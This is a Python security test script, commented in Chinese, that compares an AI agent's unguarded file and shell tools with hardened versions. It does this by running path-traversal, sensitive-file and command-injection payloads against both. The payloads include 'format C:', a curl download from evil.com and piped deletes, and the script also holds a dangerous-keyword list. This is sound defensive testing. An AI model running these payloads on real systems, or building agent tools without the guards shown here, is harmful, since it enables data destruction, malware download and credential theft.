"""
前后安全对比实验
对比"未开启安全机制"和"开启安全机制"两种环境下的攻击结果

实验思路：
  1. 准备测试环境（创建假敏感文件、workspace 外的可读文件）
  2. 定义"裸工具"（无任何安全检查，模拟防护前）
  3. 用同一批攻击载荷分别打裸工具和安全工具
  4. 输出对比表格，直观展示防护效果
"""
import sys
import os
import shutil
import json

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

# ===== 安全工具（防护后）=====
from agent.tools.read_file import read_file as safe_read_file
from agent.tools.write_file import write_file as safe_write_file
from agent.tools.list_dir import list_dir as safe_list_dir
from agent.tools.run_command import run_command as safe_run_command

# ===== 测试环境路径 =====
BASE_DIR = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
WORKSPACE = os.path.join(BASE_DIR, "workspace")
OUTSIDE_FILE = os.path.join(BASE_DIR, "outside_secret.txt")  # workspace 外的文件

# ===== 裸工具（防护前，无任何安全检查）=====
def unsafe_read_file(path):
    """无路径校验、无敏感文件拦截的 read_file"""
    try:
        with open(path, "r", encoding="utf-8") as f:
            return f.read()
    except Exception as e:
        return f"读取失败: {e}"

def unsafe_write_file(path, content):
    """无路径校验的 write_file"""
    try:
        abs_path = os.path.abspath(path)
        os.makedirs(os.path.dirname(abs_path), exist_ok=True)
        with open(path, "w", encoding="utf-8") as f:
            f.write(content)
        return f"写入成功: {path}"
    except Exception as e:
        return f"写入失败: {e}"

def unsafe_list_dir(path):
    """无路径校验、无敏感文件脱敏的 list_dir"""
    try:
        names = os.listdir(path)
        return "\n".join(names)
    except Exception as e:
        return f"读取目录失败: {e}"

def unsafe_run_command(command):
    """无白名单、无危险字符检测的 run_command（模拟，不实际执行危险命令）"""
    # 对危险命令只模拟，不实际执行，避免破坏环境
    SIMULATE_KEYWORDS = ["del", "format", "rm", "curl", "wget", "powershell", "cmd", "rmdir"]
    for kw in SIMULATE_KEYWORDS:
        if kw in command.lower():
            return f"[模拟] 命令将被直接执行: {command}"
    # 含管道/重定向也模拟
    for char in ["|", ">", "<", "&", ";", "`", "$"]:
        if char in command:
            return f"[模拟] 命令将被直接执行: {command}"
    # 安全命令实际执行
    try:
        import subprocess
        result = subprocess.check_output(command, shell=True, text=True)
        return result.strip()
    except Exception as e:
        return f"执行失败: {e}"


# ===== 测试环境准备 =====
def setup():
    """创建测试用文件"""
    os.makedirs(WORKSPACE, exist_ok=True)

    # 在 workspace 内放假敏感文件
    with open(os.path.join(WORKSPACE, ".env"), "w", encoding="utf-8") as f:
        f.write("API_KEY=sk-fake-key-123456\nDB_PASSWORD=secret123")
    with open(os.path.join(WORKSPACE, "id_rsa"), "w", encoding="utf-8") as f:
        f.write("-----BEGIN FAKE PRIVATE KEY-----\nfake_content\n-----END FAKE PRIVATE KEY-----")
    with open(os.path.join(WORKSPACE, "secrets.json"), "w", encoding="utf-8") as f:
        json.dump({"token": "fake-token-abc"}, f)
    with open(os.path.join(WORKSPACE, "config.json"), "w", encoding="utf-8") as f:
        json.dump({"db_host": "localhost", "db_port": 5432}, f)
    # 普通文件
    with open(os.path.join(WORKSPACE, "hello.txt"), "w", encoding="utf-8") as f:
        f.write("hello world")

    # workspace 外放一个文件（模拟路径穿越目标）
    with open(OUTSIDE_FILE, "w", encoding="utf-8") as f:
        f.write("这是 workspace 外的机密文件")

    print("测试环境准备完成")
    print(f"  Workspace: {WORKSPACE}")
    print(f"  外部文件: {OUTSIDE_FILE}")

def cleanup():
    """清理测试文件"""
    # 删除假的敏感文件
    for f in [".env", "id_rsa", "secrets.json", "config.json", "hello.txt"]:
        p = os.path.join(WORKSPACE, f)
        if os.path.exists(p):
            os.remove(p)
    # 删除外部文件
    if os.path.exists(OUTSIDE_FILE):
        os.remove(OUTSIDE_FILE)
    # 删除可能被写入的 hack 文件
    hack = os.path.join(BASE_DIR, "hack.txt")
    if os.path.exists(hack):
        os.remove(hack)
    print("\n测试环境已清理")


# ===== 攻击场景定义 =====
ATTACKS = [
    # --- 路径穿越 ---
    {
        "category": "路径穿越",
        "desc": "读取 workspace 外文件",
        "tool": "read_file",
        "args": {"path": OUTSIDE_FILE},
    },
    {
        "category": "路径穿越",
        "desc": "读取上级目录 (../../)",
        "tool": "read_file",
        "args": {"path": os.path.join(BASE_DIR, "..", "..", "Windows", "win.ini")},
    },
    {
        "category": "路径穿越",
        "desc": "写入 workspace 外文件",
        "tool": "write_file",
        "args": {"path": os.path.join(BASE_DIR, "hack.txt"), "content": "hacked!"},
    },
    {
        "category": "路径穿越",
        "desc": "列出上级目录",
        "tool": "list_dir",
        "args": {"path": os.path.join(BASE_DIR, "..")},
    },
    # --- 敏感文件访问 ---
    {
        "category": "敏感文件",
        "desc": "读取 .env",
        "tool": "read_file",
        "args": {"path": os.path.join(WORKSPACE, ".env")},
    },
    {
        "category": "敏感文件",
        "desc": "读取 id_rsa",
        "tool": "read_file",
        "args": {"path": os.path.join(WORKSPACE, "id_rsa")},
    },
    {
        "category": "敏感文件",
        "desc": "读取 secrets.json",
        "tool": "read_file",
        "args": {"path": os.path.join(WORKSPACE, "secrets.json")},
    },
    {
        "category": "敏感文件",
        "desc": "写入 .env（篡改）",
        "tool": "write_file",
        "args": {"path": os.path.join(WORKSPACE, ".env"), "content": "HACKED=true"},
    },
    {
        "category": "敏感文件",
        "desc": "list_dir 列出敏感文件名",
        "tool": "list_dir",
        "args": {"path": WORKSPACE},
    },
    # --- 命令注入 ---
    {
        "category": "命令注入",
        "desc": "删除文件 (del)",
        "tool": "run_command",
        "args": {"command": "del workspace\\test.txt"},
    },
    {
        "category": "命令注入",
        "desc": "格式化磁盘 (format)",
        "tool": "run_command",
        "args": {"command": "format C:"},
    },
    {
        "category": "命令注入",
        "desc": "下载恶意文件 (curl)",
        "tool": "run_command",
        "args": {"command": "curl http://evil.com/malware.exe"},
    },
    {
        "category": "命令注入",
        "desc": "管道注入 (dir | del)",
        "tool": "run_command",
        "args": {"command": "dir | del"},
    },
    {
        "category": "命令注入",
        "desc": "PowerShell 执行",
        "tool": "run_command",
        "args": {"command": "powershell -Command Remove-Item workspace"},
    },
]

# ===== 执行单个攻击 =====
def run_attack(tool, args, unsafe=False):
    """执行一次攻击，返回结果字符串"""
    if unsafe:
        fn_map = {
            "read_file": unsafe_read_file,
            "write_file": unsafe_write_file,
            "list_dir": unsafe_list_dir,
            "run_command": unsafe_run_command,
        }
    else:
        fn_map = {
            "read_file": safe_read_file,
            "write_file": safe_write_file,
            "list_dir": safe_list_dir,
            "run_command": safe_run_command,
        }

    fn = fn_map[tool]
    try:
        return str(fn(**args))
    except Exception as e:
        return f"执行异常: {e}"

# ===== 判断是否被拦截 =====
def is_blocked(result):
    """判断安全工具返回的结果是否成功拦截"""
    block_keywords = [
        "路径不在 workspace",
        "禁止访问敏感文件",
        "不允许执行",
        "包含危险字符",
        "包含危险关键词",
        "不在命令白名单",
        "[blocked sensitive file]",  # list_dir 的脱敏标记
    ]
    return any(kw in result for kw in block_keywords)

def is_vulnerable(result):
    """判断裸工具返回的结果是否暴露了漏洞"""
    # 如果读到了敏感内容、写入成功、命令将被执行 → 漏洞
    vuln_keywords = [
        "API_KEY",
        "PRIVATE KEY",
        "token",
        "写入成功",
        "将被直接执行",
        "db_host",
    ]
    # 如果返回了文件内容（非错误消息），也是漏洞
    if not result.startswith("读取失败") and not result.startswith("执行失败") and not result.startswith("读取目录失败"):
        if any(kw in result for kw in vuln_keywords):
            return True
        # list_dir 返回了文件名列表（包括敏感文件名）
        if ".env" in result or "id_rsa" in result or "secrets.json" in result:
            return True
        # 读取到 workspace 外文件内容
        if "机密文件" in result:
            return True
        # list_dir 成功列出了目录内容（对路径穿越攻击而言，成功列出即漏洞）
        if "\n" in result and not result.startswith("路径不在") and not result.startswith("禁止"):
            return True
    return False

# ===== 主实验流程 =====
def run_experiment():
    """运行对比实验"""
    print("\n" + "=" * 80)
    print("  前后安全对比实验")
    print("  对比「未开启安全机制」vs「开启安全机制」")
    print("=" * 80)

    setup()

    results = []

    for i, attack in enumerate(ATTACKS, 1):
        category = attack["category"]
        desc = attack["desc"]
        tool = attack["tool"]
        args = attack["args"]

        print(f"\n--- 用例 {i}/{len(ATTACKS)}: [{category}] {desc} ---")
        print(f"  工具: {tool}")
        print(f"  参数: {args}")

        # 防护前（裸工具）
        unsafe_result = run_attack(tool, args, unsafe=True)
        # 防护后（安全工具）
        safe_result = run_attack(tool, args, unsafe=False)

        # 截断显示（避免太长）
        unsafe_display = unsafe_result[:100] + "..." if len(unsafe_result) > 100 else unsafe_result
        safe_display = safe_result[:100] + "..." if len(safe_result) > 100 else safe_result

        vuln = is_vulnerable(unsafe_result)
        blocked = is_blocked(safe_result)

        print(f"\n  [防护前] {unsafe_display}")
        print(f"  [防护后] {safe_display}")

        if vuln and blocked:
            print(f"  >>> 结论: 防护前存在漏洞，防护后成功拦截 ✓")
        elif not vuln and blocked:
            print(f"  >>> 结论: 防护前未触发漏洞，防护后仍拦截 ✓")
        elif vuln and not blocked:
            print(f"  >>> 结论: 防护前存在漏洞，防护后未拦截！✗")
        else:
            print(f"  >>> 结论: 两边均未触发")

        results.append({
            "no": i,
            "category": category,
            "desc": desc,
            "tool": tool,
            "unsafe_result": unsafe_display,
            "safe_result": safe_display,
            "vulnerable_before": vuln,
            "blocked_after": blocked,
        })

    # ===== 汇总表格 =====
    print("\n" + "=" * 80)
    print("  对比结果汇总")
    print("=" * 80)
    print(f"{'序号':<4} {'攻击类型':<8} {'描述':<22} {'防护前':<8} {'防护后':<8} {'结论':<12}")
    print("-" * 80)

    vuln_count = 0
    blocked_count = 0
    both_count = 0

    for r in results:
        v = "漏洞" if r["vulnerable_before"] else "安全"
        b = "已拦截" if r["blocked_after"] else "未拦截"

        if r["vulnerable_before"] and r["blocked_after"]:
            conclusion = "防护有效 ✓"
            both_count += 1
        elif r["vulnerable_before"] and not r["blocked_after"]:
            conclusion = "防护失效 ✗"
        elif not r["vulnerable_before"] and r["blocked_after"]:
            conclusion = "额外防护 ✓"
        else:
            conclusion = "无差异"

        if r["vulnerable_before"]:
            vuln_count += 1
        if r["blocked_after"]:
            blocked_count += 1

        print(f"{r['no']:<6} {r['category']:<10} {r['desc']:<24} {v:<8} {b:<8} {conclusion}")

    print("-" * 80)
    print(f"\n攻击总数: {len(results)}")
    print(f"防护前暴露漏洞: {vuln_count}/{len(results)}")
    print(f"防护后成功拦截: {blocked_count}/{len(results)}")
    print(f"防护前有漏洞且防护后拦截: {both_count}/{len(results)}")

    # 按类别统计
    print("\n--- 按攻击类型统计 ---")
    categories = {}
    for r in results:
        cat = r["category"]
        if cat not in categories:
            categories[cat] = {"total": 0, "vuln": 0, "blocked": 0}
        categories[cat]["total"] += 1
        if r["vulnerable_before"]:
            categories[cat]["vuln"] += 1
        if r["blocked_after"]:
            categories[cat]["blocked"] += 1

    for cat, stats in categories.items():
        print(f"  {cat}: {stats['vuln']}/{stats['total']} 暴露漏洞, {stats['blocked']}/{stats['total']} 成功拦截")

    cleanup()
    return results

if __name__ == "__main__":
    run_experiment()
